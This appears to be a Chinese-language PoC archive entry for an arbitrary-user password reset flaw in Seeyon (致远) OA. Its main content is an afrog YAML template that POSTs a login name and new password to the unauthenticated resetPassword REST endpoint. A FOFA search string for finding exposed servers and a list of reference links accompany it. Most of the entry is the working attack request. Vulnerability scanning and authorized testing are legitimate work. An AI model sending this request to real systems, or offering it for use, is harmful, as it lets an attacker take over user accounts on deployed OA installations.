---
title: 'seeyon-resetpassword-anyuser: 致远OA resetPassword任意用户密码修改漏洞'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: seeyon致远OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-resetpassword-anyuser.yaml
biupoc_url: https://poc.biu.life/ti/9_nqVIJcAs2vIY9vQJ7drJ4UC-R6G7vZFQXA7H43RcMwsNmW_zHHPraKNQjVDWGBtHASja7_6XNp-hw7senTZzGivr19KABYeLVFanTjaOfW8Wz915EHbxmWoMsm2d5cyUHp9qI
references:
- https://github.com/AboSteam/POPC/blob/main/%E8%87%B4%E8%BF%9COA%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17699582.html
- https://zhuanlan.zhihu.com/p/656081347
- https://stack.chaitin.com/tool/detail/1227
- https://cn-sec.com/archives/2053893.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9C%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9.md
- https://cn-sec.com/archives/2528364.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9C-OA-%E6%9C%AA%E6%8E%88%E6%9D%83%E7%9F%AD%E4%BF%A1%E9%AA%8C%E8%AF%81%E7%A0%81%E7%BB%95%E8%BF%87%E9%87%8D%E7%BD%AE%E5%AF%86%E7%A0%81%E6%BC%8F%E6%B4%9E.md
- https://github.com/fliggyaa/fscanpoc
---

# seeyon-resetpassword-anyuser: 致远OA resetPassword任意用户密码修改漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9_nqVIJcAs2vIY9vQJ7drJ4UC-R6G7vZFQXA7H43RcMwsNmW_zHHPraKNQjVDWGBtHASja7_6XNp-hw7senTZzGivr19KABYeLVFanTjaOfW8Wz915EHbxmWoMsm2d5cyUHp9qI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：seeyon致远OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

致远OA resetPassword任意用户密码修改漏洞，注意：参数 loginName 需要真实存在的用户名FOFA: app="致远互联-OA"

## PoC

```yaml
id: seeyon-resetpassword-anyuser

info:
  name: 致远OA resetPassword任意用户密码修改漏洞
  author: zan8in
  severity: high
  description: |-
    致远OA resetPassword任意用户密码修改漏洞，注意：参数 loginName 需要真实存在的用户名
    FOFA: app="致远互联-OA"
  tags: seeyon,resetpassword
  created: 2023/09/12

rules:
  r0:
    request:
      method: POST
      path: /seeyon/rest/phoneLogin/phoneCode/resetPassword
      headers:
        Content-Type: application/json
      body: |
        {"loginName":"afrogtest","password":"admin@123456"}
    expression: |
      response.status == 500 && response.body.bcontains(b'"code" : 500') && response.body.bcontains(b'"success" : false') && response.body.bcontains(b'"message" : null')
expression: r0()
```

独立文件：[`pocs/2025/2025_seeyon-resetpassword-anyuser-致远oa-resetpassword任意用户密码修改漏洞.yaml`](../../pocs/2025/2025_seeyon-resetpassword-anyuser-致远oa-resetpassword任意用户密码修改漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-resetpassword-anyuser.yaml
- https://github.com/AboSteam/POPC/blob/main/%E8%87%B4%E8%BF%9COA%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17699582.html
- https://zhuanlan.zhihu.com/p/656081347
- https://stack.chaitin.com/tool/detail/1227
- https://cn-sec.com/archives/2053893.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9C%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9.md
- https://cn-sec.com/archives/2528364.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9C-OA-%E6%9C%AA%E6%8E%88%E6%9D%83%E7%9F%AD%E4%BF%A1%E9%AA%8C%E8%AF%81%E7%A0%81%E7%BB%95%E8%BF%87%E9%87%8D%E7%BD%AE%E5%AF%86%E7%A0%81%E6%BC%8F%E6%B4%9E.md
- https://github.com/fliggyaa/fscanpoc
